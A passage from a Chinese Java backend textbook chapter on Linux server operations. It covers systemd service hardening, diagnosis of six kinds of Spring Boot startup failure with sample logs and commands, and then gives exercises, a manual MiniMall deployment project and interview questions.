`NoNewPrivileges` 禁止进程通过 setuid 程序提权； `ProtectSystem=strict` 让整个文件系统对该服务只 读，只有 `ReadWritePaths` 列出的目录可写； `ProtectHome` 隐藏所有用户的家目录； `PrivateTmp` 给服务 一个独立的 `/tmp` 。代价是必须清楚应用要写哪些位置：日志目录写进了 `ReadWritePaths` ，Tomcat 的 临时目录在私有 `/tmp` 中没有问题，但如果应用还要保存上传的文件、生成堆转储，对应目录也要列进 去。开启后要回归测试日志写入、文件上传以及 `jcmd` 、 `jstack` 等诊断命令是否仍然可用（它们依赖 `/tmp` 下的文件与目标 JVM 通信）。 `systemd-analyze security minimall` 会给服务的暴露程度打分， 并列出可以加强的项目。

### 50.17.6 排查启动失败：六类故障 MUST KNOW

无论哪种故障，第一步都一样：

`systemctl status minimall` 看 Active 行与退出码： `status=1/FAILURE` 、 `203/EXEC` 、 `9/KILL` ……

`journalctl -u minimall -n 100 --no-pager` 看完整的启动输出，日志文件里不一定有

**找第一个关键标志**

`APPLICATION FAILED TO START` 、最后一个 `Caused by` 、JVM 的 `Error` 行

**对照下面六类故障**

每类都有固定的验证命令

**修复后清除失败状态再启动**

`sudo systemctl reset-failed minimall` ，然后 `restart`

**故障 1：端口被占用**

**调试训练** **Address already in use** **现象（Symptom）**： `systemctl status minimall` 显示 `activating (auto-restart)` ，一分钟左右后变 成 `failed` 。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**错误信息（Error Message）**： journalctl -u minimall 中的应用输出（运行结果，取自笔者让两个实 例监听同一端口的实测，长行已折行）：

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* APPLICATION FAILED TO START

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* Description:

Web server failed to start. Port 8080 was already in use. Action:

Identify and stop the process that's listening on port 8080 or configure this application to listen on another port.

随后是 systemd 的记录，示例输出（Ubuntu 24.04，节选）：

minimall.service: Main process exited, code=exited, status=1/FAILURE minimall.service: Scheduled restart job, restart counter is at 5.

minimall.service: Start request repeated too quickly. minimall.service: Failed with result 'exit-code'.

**可能原因（Possible Causes）**：1. 之前用 nohup java -jar 手动启动的实例还在运行；2. 别的软件也 用了 8080（Jenkins、另一个 Tomcat）；3. 同一个服务被注册了两次（例如单元文件复制成了 minimall2.service ）。

**排查过程（Investigation）**：1. sudo ss -tlnp \| grep :8080 找到占用者的 PID；2. ps -o pid,user,etime,cmd -p \<PID\> 看它是谁、运行了多久、命令行是什么；本例中它的用户是 deploy 而不 是 minimall，已经运行了 3 天，正是那个被遗忘的手动实例。注意不能靠 PPID 区分：手动启动的进程 在 SSH 退出后通常会被 1 号进程收养，PPID 同样是 1； systemctl status \<PID\> 能看出它属于某个 SSH 会话的 session-\*.scope ，而不是 minimall.service 。

**根本原因（Root Cause）**：Spring Boot 的故障分析器把底层的 java.net.BindException: Address already in use 翻译成了上面那段说明。应用以退出码 1 退出， Restart=on-failure 每 5 秒重启一 次，300 秒内第 5 次失败后，systemd 按 StartLimitBurst 放弃。

**修复（Fix）**：

**Shell**

kill \<PID\> _# 先 SIGTERM，确认它退出_ sudo systemctl reset-failed minimall _# 清除启动次数限制_

sudo systemctl restart minimall

如果占用者是另一个必须保留的服务，就在 minimall.env 中加一行 SERVER\_PORT=8081 换端口。 **预防（Prevention）**：一台服务器上的同一个应用只用一种方式管理，手动验证结束后立即停掉手动实 例；部署脚本在启动前用 ss 检查端口是否空闲。

**故障 2：Java 版本不对** 服务器上的 Java 比编译时的版本旧，示例输出（Ubuntu 24.04，服务器默认 Java 为 17，jar 用 JDK 21 编 译）：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

Exception in thread "main" java.lang.UnsupportedClassVersionError: com/example/minimall/MiniMallApplication has been compiled by a more recent version of the Java Runtime (class file version 65.0), this version of the Java Runtime only

 recognizes class file versions up to 61.0 ...

 at org.springframework.boot.loader.launch.Launcher.launch(Launcher.java:99) at org.springframework.boot.loader.launch.Launcher.launch(Launcher.java:64)

 at org.springframework.boot.loader.launch.JarLauncher.main(JarLauncher.java:40)

笔者手里只有 JDK 21，为了确认这段报错的真实格式，把 jar 中主类的版本号改成 66（Java 22）后用 JDK 21 运行，得到了格式完全相同的报错，只是数字为 66.0 与 65.0。读法：**class 文件版本 = Java 版本 +** **44**，65 是 Java 21，61 是 Java 17，52 是 Java 8。有意思的是堆栈里的 JarLauncher 已经运行起来了： Spring Boot 3 的启动器按 Java 17 编译，所以 Java 17 能加载它，失败发生在加载你的主类时。如果服务器 是 Java 11，连启动器都加载不了，报错变成 Error: LinkageError occurred while loading main class org.springframework.boot.loader.launch.JarLauncher （同样经过实测），后面跟着 class file version

### 61.0 ... up to 55.0 。确认两边的版本：

**Shell**

java -version _# 服务器默认的 java_ readlink -f "$(command -v java)" _# 它实际是哪个 JDK_

unzip -p app/minimall.jar BOOT-INF/classes/com/example/minimall/MiniMallApplication.class \| file -

### 最后一条从 jar 中取出主类交给 file 识别，运行结果：

/dev/stdin: compiled Java class data, version 65.0 (Java SE 21)

### 修复：安装 JDK 21，并确保单元文件 ExecStart 中的绝对路径指向它（多版本共存时用 update-

### alternatives --config java ，或在 ExecStart 中直接写 /usr/lib/jvm/java-21-openjdk- amd64/bin/java ）。注意前台手动启动用的是 PATH 中的 java，systemd 用的是 ExecStart 里写死的那个， 两者可能不同。

### 故障 3：配置错误

### 缺少环境变量。MiniMall 的 JWT 密钥没有默认值，环境文件里漏了它（或者变量名拼错），启动失败。运 行结果（最外层异常的长路径已省略）：

org.springframework.beans.factory.BeanCreationException: Error creating bean with name 'jwtService' defined in URL \[jar:nested:/.../minimall.jar/!BOOT-INF/classes/!/...\]: Unexpected exception during bean creation

... Caused by: org.springframework.util.PlaceholderResolutionException: Could not resolve

 placeholder 'JWT\_SECRET' in value "${JWT\_SECRET}" \<-- "${minimall.jwt.secret}"

### 最后一个 Caused by 把链条说得很清楚： minimall.jwt.secret 引用了 ${JWT\_SECRET} ，而环境中没有这个

变量。检查环境文件时只看变量名，**不要把密钥打印到屏幕上**： sudo grep -c '^JWT\_SECRET=' /etc/minimall/minimall.env 输出 1 表示存在。如果整个环境文件都不存在（路径写错），systemd 根本不 会执行 java，状态中会看到 Failed with result 'resources' ，journal 中有 Failed to load environment files: No such file or directory 。

### YAML 格式错误。在 /opt/minimall/config/application-prod.yml 中用 Tab 缩进了一行，运行结果：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

01:24:48.480 \[main\] ERROR org.springframework.boot.SpringApplication -- Application run failed while scanning for the next token

found character '\\t(TAB)' that cannot start any token. (Do not use \\t(TAB) for indentation) in 'reader', line 5, column 1:

 url: jdbc:mysql://localhost:330 ... ^

### 注意两个细节：这行日志的格式与平时不同，因为配置文件在日志系统初始化之前就要解析，所以这个错误只 出现在控制台（journal）里， logs/minimall.log 中一个字都没有，只盯着日志文件的人会以为应用“没有 任何报错就退出了”；报错也没有说是哪个文件，只给出第 5 行第 1 列和该行的开头。找出 Tab 的命令：

**Shell**

grep -n $'\\t' config/application-prod.yml _# $'\\t' 是 bash 中 Tab 字符的写法_ cat -A config/application-prod.yml _# Tab 显示为 ^I_

### 运行结果（依次为两条命令的输出）：

5: url: jdbc:mysql://localhost:3306/minimall server:$

 port: 8080$ spring:$

 datasource:$ ^Iurl: jdbc:mysql://localhost:3306/minimall$

### profile 没有激活。忘了设置 SPRING\_PROFILES\_ACTIVE 时，应用照样启动，日志第二行变成 No active

### profile set, falling back to 1 default profile: "default" ，于是 prod 中的数据库地址、日志路径都没 有生效。这种问题不报错，只能靠 50.17.2 节“启动后看三行日志”的习惯发现。

### 故障 4：权限不足

### 权限问题有一部分在 systemd 执行 java 之前就失败了，这时 status 中的退出码不是 Java 给的，而是 systemd 自己定义的：

| **status=** | **含义** | **常见原因** |
| --- | --- | --- |
| 203/EXEC | 无法执行 ExecStart 中的程序 | java 路径写错、文件不存在或没有执行权限 |
| 217/USER | 找不到 User= 指定的用户 | 还没有创建 minimall 用户，或拼写错误 |
| 200/CHDIR | 无法进入 WorkingDirectory | 目录不存在，或运行用户没有它的 x 权限 |
| 1/FAILURE | 程序自己以 1 退出 | 需要继续看应用的输出 |

### 示例输出（Ubuntu 24.04， ExecStart 中的 java 路径写错时）：

minimall.service: Failed at step EXEC spawning /usr/lib/jvm/jdk-21/bin/java: No such file or directory

minimall.service: Main process exited, code=exited, status=203/EXEC

另外三种常见情况：jar 文件不可读或符号链接指向的版本已被删除，java 输出 Error: Unable to access jarfile /opt/minimall/app/minimall.jar （这行报错笔者实测过，文件不存在时也是这句话），用 ls -lL app/minimall.jar 检查链接目标是否存在、minimall 能否读取；日志目录不可写，应用能启动但日志文件不 更新（50.9 节的调试训练）；想让应用直接监听 80 端口，普通用户无权绑定 1024 以下的端口，堆栈中出现

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

java.net.SocketException: Permission denied ，正确做法是保持 8080，让 Nginx 监听 80 并转发（第 52 章）。

**故障 5：内存不足**

**调试训练** **应用运行一段时间后被 OOM Killer 杀死** **现象（Symptom）**：一台 2 GB 内存、同时运行着 MySQL 的服务器上，MiniMall 每隔几个小时“自 己重启”一次，应用日志里没有任何错误，最后一行停在一次普通的请求上。

**错误信息（Error Message）**：示例输出（Ubuntu 24.04， systemctl status minimall 与内核日 志）：

minimall.service: A process of this unit has been killed by the OOM killer. minimall.service: Main process exited, code=killed, status=9/KILL

minimall.service: Failed with result 'oom-kill'. deploy@minimall-dev:~$ journalctl -k \| grep -i "killed process"

Nov 02 14:07:33 minimall-dev kernel: Out of memory: Killed process 4321 (java) total-vm:3768436kB, anon-rss:1621276kB, file-rss:0kB, shmem-rss:0kB, UID:998 ...

**可能原因（Possible Causes）**：1. -Xmx 设得太大，堆加上非堆内存超过了机器剩余的内存；2. 同机 的 MySQL 等进程也在增长；3. 没有交换空间，内存耗尽时没有任何缓冲；4. 应用真的存在内存泄漏 （第 15.8.5 节）。

**排查过程（Investigation）**：1. 应用日志没有异常、journal 显示 oom-kill ，说明是**内核**杀的进程 （SIGKILL 无法捕获，Java 来不及写任何日志）；2. journalctl -k 或 sudo dmesg -T 找到 Out of memory: Killed process ， anon-rss 约 1.6 GB 就是 java 被杀时实际占用的内存；3. 对照单元文件， JAVA\_OPTS 中是 -Xmx1536m ：堆 1.5 GB，再加上元空间、线程栈、代码缓存等非堆内存（第 15.11.1 节），进程实际需要接近 2 GB，而 MySQL 还要几百 MB；4. free -h 的 available 只剩一百多 MB。

**根本原因（Root Cause）**：JVM 参数与机器内存不匹配。 -Xmx 只限制堆，java 进程的实际占用通常 比 -Xmx 多出几百 MB。

**修复（Fix）**：把 JAVA\_OPTS 改为 -Xms256m -Xmx768m ，保证“java 实际占用 + MySQL + 系统”小于 物理内存；临时可以添加 1～2 GB 交换空间缓冲；长期把 MySQL 迁到独立的服务器或云数据库。 **预防（Prevention）**：上线前在测试环境压测，观察进程的 RSS 稳定在多少；监控内存使用率（第 54 章）；在 JAVA\_OPTS 中保留 -XX:+ExitOnOutOfMemoryError ，需要现场时再加 - XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/opt/minimall/logs （第 15.9.2 节），让 Java 自 己的堆溢出能被记录、能触发自动重启。

内存问题还有另外两种面孔，要能一眼区分。**JVM 根本启动不了**： -Xms 超过了机器能提供的内存，例如在 2 GB 的机器上设置 -Xms4g 。示例输出（Ubuntu 24.04；笔者在 Windows 上用 -Xms300g 实测，后三行格 式相同、只是字节数不同，第一行括号里的原因则是 Windows 的说法）：

OpenJDK 64-Bit Server VM warning: INFO: os::commit\_memory(0x0000000700000000, 4294967296, 0) failed; error='Not enough space' (errno=12)

\# # There is insufficient memory for the Java Runtime Environment to continue.

\# Native memory allocation (mmap) failed to map 4294967296 bytes. Error detail: G1 virtual space

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**Java 堆溢出**：堆被用满，JVM 抛出 OutOfMemoryError 。加了 -XX:+ExitOnOutOfMemoryError 时，运行结果 （笔者用一个不断分配 1 MB 数组的程序配合 -Xmx32m 实测）：

Terminating due to java.lang.OutOfMemoryError: Java heap space

进程以退出码 3 退出， Restart=on-failure 会自动拉起它。三种情况的区别：启动不了看 journal 中的 insufficient memory ；被内核杀死看 oom-kill 与 journalctl -k ；堆溢出看 OutOfMemoryError 与堆转储 文件。

**故障 6：数据库连不上** 精简版 MiniMall 在启动时执行 Flyway 数据库迁移，数据库不可达时启动直接失败。运行结果（只保留最外 层的 Flyway 异常与最内层的原因；笔者在 Windows 上实测，最后一行多一个 : getsockopt ，Linux 上就 是 Connection refused ）：

Caused by: org.flywaydb.core.internal.exception.FlywaySqlException: Unable to obtain connection from database: Communications link failure

The last packet sent successfully to the server was 0 milliseconds ago. The driver has not received any packets from the server.

... Caused by: java.net.ConnectException: Connection refused

用户名或密码错误时，同一位置的报错是（运行结果）：

SQL State : 28000 Error Code : 1045

Message : Access denied for user 'minimall'@'localhost' (using password: YES)

两种报错指向不同的方向： Communications link failure + Connection refused 是**网络层面连不上**，按 “MySQL 在不在运行（ systemctl status mysql ）→ 监听在哪个地址（ sudo ss -tlnp \| grep 3306 ）→ 应 用服务器能不能连到这个端口（ nc -zv 数据库地址 3306 ）”的顺序查； Access denied 说明网络已经通 了，是**账号、密码或授权的问题**，用 mysql -h 地址 -u minimall -p 手动登录验证，再检查 DB\_PASSWORD 有 没有多余的空格或引号。

WSL2 有一个专属陷阱：MySQL 装在 Windows 上（或运行在 Docker Desktop 中）， DB\_URL 写 localhost:3306 ，在 WSL2 里连接的是 WSL2 自己，必然 Connection refused 。要么把 MySQL 装进 WSL2；要么用 50.11.3 节 ip route 显示的网关地址（Windows 主机）连接，并确保 Windows 上的 MySQL 监听 0.0.0.0 、账号允许从该网段登录、Windows 防火墙放行 3306。较新的 WSL 版本还支持“镜 像网络模式”（在 Windows 用户目录的 .wslconfig 中设置 networkingMode=mirrored ），此时两边共享 localhost 。

最后提醒一个容易误判的情况：如果应用在启动时**不访问**数据库（没有 Flyway，连接池又是在第一次使用时 才建立连接），数据库连不上时应用会正常启动，直到第一个请求才报 500。这时 /actuator/health 会返回 {"status":"DOWN"} ，所以部署脚本检查的是 health 的内容，而不只是“端口通了”。

| **关键报错** | **故障类型** | **第一条验证命令** |
| --- | --- | --- |
| Port 8080 was already in use | 端口占用 | sudo ss -tlnp \| grep :8080 |
| UnsupportedClassVersionError | Java 版本 | readlink -f "$(command -v java)" |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

| **关键报错** | **故障类型** | **第一条验证命令** |
| --- | --- | --- |
| Could not resolve placeholder 、 while scanning forthe next token | 配置错误 | sudo grep -c '^变量名=' 环境文件 、 cat -A配置文件 |
| 203/EXEC 、 217/USER 、 Permission denied | 权限或路径 | ls -l 、 namei -l 路径 、 id minimall |
| oom-kill 、 insufficient memory 、 OutOfMemoryError | 内存 | journalctl -k 、 free -h |
| Communications link failure 、 Access denied for user | 数据库 | nc -zv 地址 3306 、 mysql -h 地址 -u 用户-p |

### 50.18 本章练习

### 本章练习用到的真实日志放在 配套源码/章节示例/ch50-linux-deploy/sample-logs/ （与正文 50.7 节分析的

### 是同一份，路径与端口已改写为服务器上的形式），请在 WSL2 或虚拟机中完成。

## 一、概念题

**练习 50-1**　当前目录是 /opt/minimall/logs ，当前用户是 deploy，依次执行下面五条命令，写出每一条 执行后 pwd 的输出： cd .. 、 cd ./app/../releases 、 cd ~ 、 cd - 、 cd /tmp/../var/log 。 **练习 50-2**　/opt/minimall/logs 的权限是 drwxrwxr-x minimall minimall ，其中的 minimall.log 是 - rw-r----- minimall minimall 。用户 deploy 在 minimall 组里。deploy 能否：(1) 读 minimall.log ；(2) 修改它；(3) 删除它；(4) 在 logs 中新建文件？分别说明依据。

### 练习 50-3　kill -15 与 kill -9 对一个 Spring Boot 进程分别意味着什么？为什么单元文件中要写 SuccessExitStatus=143 ？在容器平台上看到退出码 137，通常说明发生了什么？

### 练习 50-4　ss -tlnp 中 127.0.0.1:8080 与 \*:8080 有什么区别？为什么会出现“服务器上 curl localhost:8080 正常，别人访问不了”的情况？至少说出三种可能的原因。

### 练习 50-5　systemctl start 与 systemctl enable 有什么区别？什么时候必须执行 daemon-reload ？为什 么 systemctl start minimall 返回成功并不代表应用已经可以提供服务？

## 二、代码阅读题

### 练习 50-6　access.log 的内容如下（格式与正文相同），写出两条命令的输出：

127.0.0.1 \[02/Nov/2026:01:30:01 +0000\] "GET /api/products/1 HTTP/1.1" 200 145 12 127.0.0.1 \[02/Nov/2026:01:30:02 +0000\] "GET /api/products/4 HTTP/1.1" 500 230 8

127.0.0.1 \[02/Nov/2026:01:30:02 +0000\] "POST /api/orders HTTP/1.1" 409 205 31 127.0.0.1 \[02/Nov/2026:01:30:03 +0000\] "GET /api/products/4 HTTP/1.1" 500 230 7

127.0.0.1 \[02/Nov/2026:01:31:10 +0000\] "POST /api/orders HTTP/1.1" 201 97 64 127.0.0.1 \[02/Nov/2026:01:31:11 +0000\] "GET /api/products/99 HTTP/1.1" 404 191 5

**Shell**

awk '$7 \>= 400 {print $7}' access.log \| sort \| uniq -c \| sort -rn awk '$9 \> 30 {print $5, $9}' access.log

### 练习 50-7　某台服务器上 ls -l 的部分结果如下。指出其中的两个安全问题，并给出修复命令。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

-rwxr-x--- 1 root root 1858 Nov 2 10:20 /opt/minimall/bin/deploy.sh -rw-r--r-- 1 root root 412 Nov 2 10:05 /etc/minimall/minimall.env

-rw-r--r-- 1 deploy deploy 411 Nov 2 09:58 /home/deploy/.ssh/id\_ed25519 drwxr-x--- 2 minimall minimall 4096 Nov 2 10:21 /opt/minimall/logs

### 练习 50-8　同事写了下面这个单元文件，服务确实能启动。找出其中至少五个问题，并说明每个问题会在 什么时候造成麻烦。

**/etc/systemd/system/minimall.service** **INI**

\[Service\] User=root

WorkingDirectory=/home/deploy ExecStart=java -Xmx512m -jar minimall.jar --spring.profiles.active=prod

Environment=DB\_PASSWORD=minimall123 Restart=always

### 练习 50-9　下面这条命令执行后，应用的标准输出和标准错误分别去了哪里？如果服务器上的 Java 版本太

### 旧、JVM 报 UnsupportedClassVersionError 启动失败，你能在 console.log 里看到原因吗？怎样改正？

**Shell**

nohup java -jar app/minimall.jar 2\>&1 \> console.log &

## 三、编程练习

### 练习 50-10　针对 sample-logs/access\_log.2026-11-02.log 写出命令：(1) 列出耗时最长的 3 个请求，输 出“耗时 方法 路径”；(2) 统计每分钟的请求数，输出形如 12 01:27 。

### 练习 50-11　编写脚本 clean-logs.sh ：删除 /opt/minimall/logs 中 14 天前的 \*.gz 滚动日志，以及 7

### 天前的 \*.hprof 堆转储文件，删除时打印文件名；目录可以通过环境变量 LOG\_DIR 覆盖；目录不存在时报错 退出。再写出一行 crontab，让它以 minimall 用户的身份每天 03:15 执行，并把输出追加到 logs/clean.log 。

### 练习 50-12　用 bash 编写函数 wait\_for\_health URL TIMEOUT ：每秒检查一次 URL，响应中包含 "status":"UP" 就返回 0；超过 TIMEOUT 秒仍未成功就返回 1。写出函数和一个调用示例。

## 四、调试练习

### 练习 50-13　在 Windows 上用记事本编辑好 deploy.sh ，上传到服务器并 chmod +x ，执行时报错。找出 原因并修复，说明以后如何预防。

### 示例输出（Ubuntu 24.04）：

deploy@minimall-dev:/opt/minimall/bin$ ./deploy.sh /tmp/minimall-0.0.1-SNAPSHOT.jar /usr/bin/env: ‘bash\\r’: No such file or directory

/usr/bin/env: use -\[v\]S to pass options in shebang lines

### 用 file 检查脚本，运行结果（笔者在 Git Bash 中把 50.16.3 节的 deploy.sh 转成 CRLF 后检查得到，长行 已折行）：

deploy.sh: Bourne-Again shell script, Unicode text, UTF-8 text executable, with CRLF line terminators

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 练习 50-14　为了使用最新的 JDK，同事把 Temurin 的压缩包解压到了 /opt ，并修改了单元文件。服务无 法启动，找出原因并修复。

**INI**

ExecStart=/opt/jdk-21/bin/java $JAVA\_OPTS -jar /opt/minimall/app/minimall.jar

### 示例输出（Ubuntu 24.04）：

deploy@minimall-dev:~$ systemctl status minimall ...

 Active: activating (auto-restart) (Result: exit-code) since Mon 2026-11-02 11:02:41 UTC; 3s ago Process: 5120 ExecStart=/opt/jdk-21/bin/java $JAVA\_OPTS -jar ... (code=exited, status=203/EXEC) deploy@minimall-dev:~$ ls /opt

jdk-21.0.12.1+1 minimall

### 练习 50-15　MiniMall 部署在云服务器上，在服务器上 curl -s localhost:8080/actuator/health 返回

### {"status":"UP"} ，从笔记本访问 http://203.0.113.10:8080/actuator/health 却一直等到超时。服务器上 的部分检查结果如下，找出两个原因并修复。

deploy@minimall-prod:~$ sudo ss -tlnp \| grep java LISTEN 0 100 \[::ffff:127.0.0.1\]:8080 \*:\* users:(("java",pid=7788,fd=9)) deploy@minimall-prod:~$ sudo grep -n address /opt/minimall/config/application-prod.yml 3: address: 127.0.0.1

deploy@minimall-prod:~$ sudo ufw status Status: active

| To | Action | From |
| --- | --- | --- |
| -- | ------ | ---- |
| OpenSSH | ALLOW | Anywhere |
| OpenSSH (v6) | ALLOW | Anywhere (v6) |

### 练习 50-16　监控报警：根分区使用率 100%。值班同事昨天已经删除了一个 20 GB 的旧日志 minimall.log.huge ，但 df 显示空间没有回来。根据下面的输出说明原因并给出修复方法。 示例输出（Ubuntu 24.04，长行已折行）：

deploy@minimall-dev:~$ df -h / Filesystem Size Used Avail Use% Mounted on

/dev/sda1 39G 39G 0 100% / deploy@minimall-dev:~$ sudo du -sh /opt/minimall/logs

212M /opt/minimall/logs deploy@minimall-dev:~$ sudo lsof +L1 \| grep minimall

java 4321 minimall 12w REG 8,1 21474836480 0 393270 /opt/minimall/logs/minimall.log.huge (deleted)

## 五、实践任务

**练习 50-17**　在 WSL2 中用 sample-logs/ 里的两份日志复现 50.7 节的全部统计结果（错误数、错误码分 布、状态码分布、平均耗时、每分钟 5xx 次数），然后修复日志中暴露出来的 NullPointerException ：修改 配套精简版 MiniMall 的 ProductService ，让描述为 NULL 的商品返回空摘要；重新打包、用 50.16.3 节的 部署脚本发布，验证 GET /api/products/4 返回 200。

### 练习 50-18　为你部署的 MiniMall 写一页“运维手册”：服务名、运行用户、目录结构、配置与密钥的位

### 置、启动/停止/重启/查看状态的命令、查看日志的命令、发布与回滚的步骤、六类启动失败的检查命令。写

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

完后让一位同学只看手册完成一次重启和一次回滚，记录他在哪里卡住了，再修改手册。

### 50.19 迷你项目：在 WSL2 或 Linux 虚拟机上手动部署 MiniMall

**需求**

不借助 Docker 和任何自动化平台，在一台全新的 Ubuntu 24.04（WSL2 或虚拟机）上，把 MiniMall 部署

成一个“像生产环境那样”运行的服务：专用用户、规范的目录、systemd 托管、开机自启、日志可查、可 以发布与回滚；并且亲手制造一次启动失败，按本章的方法排查并写出排查记录。

**功能清单**

1. 安装 JDK 21（ `openjdk-21-jdk-headless` ）与 MySQL，创建 `minimall` 库与账号。
2. 创建系统用户 `minimall` （不能登录），按 50.17.1 节规划 `/opt/minimall` 目录，设置正确的属主与权

限。

3. 编写 `/etc/minimall/minimall.env` （root:root，600）与 `/etc/systemd/system/minimall.service` 。
4. 用 `systemctl enable --now` 启动，验证 `/actuator/health` 为 UP、商品与下单接口可用。
5. 验证自动重启（ `kill -9` 主进程）与开机自启（重启虚拟机或 `wsl --shutdown` ）。
6. 使用 50.16.3 节的部署脚本发布一个新版本，再演示一次自动回滚。
7. 配置 cron 每天备份访问日志、清理旧备份。
8. 从六类故障中任选两类制造出来（例如在环境文件中删掉 `JWT_SECRET` 、用另一个进程占住 8080），按

50.17.6 节的流程排查。

**技术要求**

- 应用进程必须以 minimall 用户运行： `ps -o user= -p <PID>` 输出 `minimall` 。
- 密码、密钥只出现在 `minimall.env` 中，不出现在单元文件、脚本和 Git 仓库里。
- 单元文件中所有程序路径都是绝对路径， `SuccessExitStatus=143` 、 `Restart=on-failure` 、 `TimeoutStopSec` 大于 30 秒。
- JVM 时区为 UTC， `-Xmx` 与机器内存相匹配，开启 `-XX:+ExitOnOutOfMemoryError` 。
- 部署脚本带 `set -euo pipefail` 、健康检查与回滚。

**实现步骤提示**

1. 先在前台以 minimall 身份手动运行一次（50.17.2 节），三行关键日志都正确再写单元文件，把“应用问 题”和“托管问题”分开。
2. 每改一次单元文件都 `daemon-reload` ；每次启动后都用 50.17.4 节的“四连查”确认状态。
3. 制造故障前先记下正常状态的输出，排查时对比着看；故障修复后记得 `reset-failed` 。
4. 排查记录按“调试训练”的格式写：现象、错误信息、可能原因、排查过程、根本原因、修复、预防。

**验收标准**

- `systemctl is-enabled minimall` 输出 `enabled` ， `systemctl is-active minimall` 输出 `active` ；重启机

器后无需人工干预即恢复服务。

- `kill -9` 主进程后 10 秒内服务自动恢复， `journalctl -u minimall` 中能看到 `Scheduled restart job` 。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

- `curl -s localhost:8080/actuator/health` 返回 `{"status":"UP"}` ；下单接口返回 201 与 23 位订单号。
- 部署脚本能发布新版本；故意发布一个坏版本时，脚本在 60 秒左右判定失败并自动回滚，服务恢复。
- `ls -l /etc/minimall/minimall.env` 显示 `-rw------- root root` ， `logs/` 中的文件属主都是 minimall。
- 提交两份排查记录，每份都能让没参与的人看懂问题是怎么被定位的。

**扩展挑战**

1. 为服务加上 50.17.5 节“深入原理”中的安全护栏，用 `systemd-analyze security minimall` 对比加固前

后的评分，并确认应用仍能正常写日志。

2. 把 cron 备份改写成 systemd 的 `.service` + `.timer` ，比较两者在日志与失败通知上的差异。
3. 再准备一台虚拟机，把 MySQL 迁移过去，处理监听地址、账号授权与防火墙，体会“数据库连不上”的

各种真实原因。

4. 写一个 `status.sh` ，一次性输出服务状态、进程 RSS、端口监听、健康检查结果、磁盘与内存余量，作为

日常巡检工具。

### 50.20 面试题

### 初级 Beginner

**Q1. 你常用哪些 Linux 命令？**

**参考答案：** 按场景回答比罗列更有说服力。文件与目录： `ls -la` 、 `cd` 、 `cp -r` 、 `mv` 、 `rm -r` 、 `mkdir -p` 、

`ln -s` ；查看与搜索： `less` 、 `tail -f` 、 `grep -n/-A/-E` 、 `find -name/-mtime` 、 `wc -l` ；文本统计： `awk` 、 `sort | uniq -c | sort -rn` 、 `sed` ；权限： `chmod` 、 `chown` 、 `sudo` ；进程： `ps aux` 、 `top` 、 `jps` 、 `kill` ； 网络： `ss -tlnp` 、 `curl` 、 `nc -zv` 、 `ip addr` ；服务： `systemctl` 、 `journalctl` ；资源： `df -h` 、 `du -sh` 、 `free -h` ；远程： `ssh` 、 `scp` 、 `rsync` 。最好能举一个真实例子，例如“用 `grep -A 30 ERROR` 加 `awk` 按分钟 统计 5xx，定位到某个商品详情的空指针”。

**考察点：** 是否真的在服务器上操作过，能否把命令和后端的日常工作（部署、查日志、查进程端口）联系起 来。

**Q2. 如何查看某个端口被哪个进程占用？**

**参考答案：** Linux 上首选 `sudo ss -tlnp | grep :8080` ， `Process` 列给出进程名和 PID；也可以 `sudo lsof`

`-nP -i :8080` ，老系统上用 `netstat -tlnp` 。要加 sudo，否则看不到其他用户进程的信息。拿到 PID 后用 `ps -o pid,user,etime,cmd -p <PID>` 判断它是谁、运行了多久，再决定是停掉它还是给自己的应用换端口。 顺带看一眼监听地址： `127.0.0.1` 只有本机能访问。

**考察点：** 命令是否熟练，是否知道 sudo 的必要性、监听地址的含义，以及拿到 PID 之后的处理思路。

**Q3. 线上日志怎么查？**

**参考答案：** 实时看用 `tail -F app.log` （滚动后仍能跟随），配合 `grep --line-buffered` 过滤；查错误用

`grep -n ERROR` 定位， `grep -A 30` 带出堆栈；按时间范围用 `awk` 比较 ISO 时间字符串，或 `journalctl -u`

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

服务`  --since --until ` ；大文件用 `less` 而不是 `vim` 或 `cat` ；压缩的旧日志用 `zgrep` 。还要注意服务器时区 （通常是 UTC）与用户反馈时间的换算，以及启动阶段的错误可能只在 journal 里，不在日志文件里。 **考察点：** 是否掌握常用组合，是否有时区、日志滚动、journal 与文件日志区别这些实战细节。

**Q4. 755、644、600 分别是什么权限？目录的 x 权限是什么意思？**

**参考答案：** 三位数字依次是属主、属组、其他人，每位是 r=4、w=2、x=1 之和。755 是 `rwxr-xr-x` ，用于 脚本和公开目录；644 是 `rw-r--r--` ，普通文件；600 是 `rw-------` ，私钥、含密码的配置。目录的 x 表示 能进入并访问其中的文件，r 表示能列出文件名，w 表示能在其中创建、删除、重命名文件；所以删除文件看 的是目录的 w，而不是文件本身的权限。

**考察点：** 数字与符号的换算，以及最容易混淆的“目录权限”语义。

### 中级 Intermediate

**Q5. kill -9 和 kill -15 有什么区别？**

**参考答案：** 15 是 SIGTERM，可以被进程捕获，JVM 会执行关闭钩子，Spring Boot 借此完成优雅停机：停 止接收新请求、等待进行中的请求、关闭连接池、刷出日志，然后以 143 退出。9 是 SIGKILL，无法捕获， 内核立即终止进程：进行中的请求被中断，缓冲区中的日志丢失，已取出未确认的 MQ 消息会被重投。所以 应该先 15、等待一段时间，必要时先用 `jstack` 或 `kill -3` 留下线程转储，最后才 9。 `systemctl stop` 自 动执行“先 SIGTERM，超过 `TimeoutStopSec` 再 SIGKILL”。

**考察点：** 是否理解信号与 JVM 关闭钩子、优雅停机的关系，以及误用 -9 的业务后果。

**Q6. 如何让程序在后台运行？&、nohup、systemd 有什么区别？**

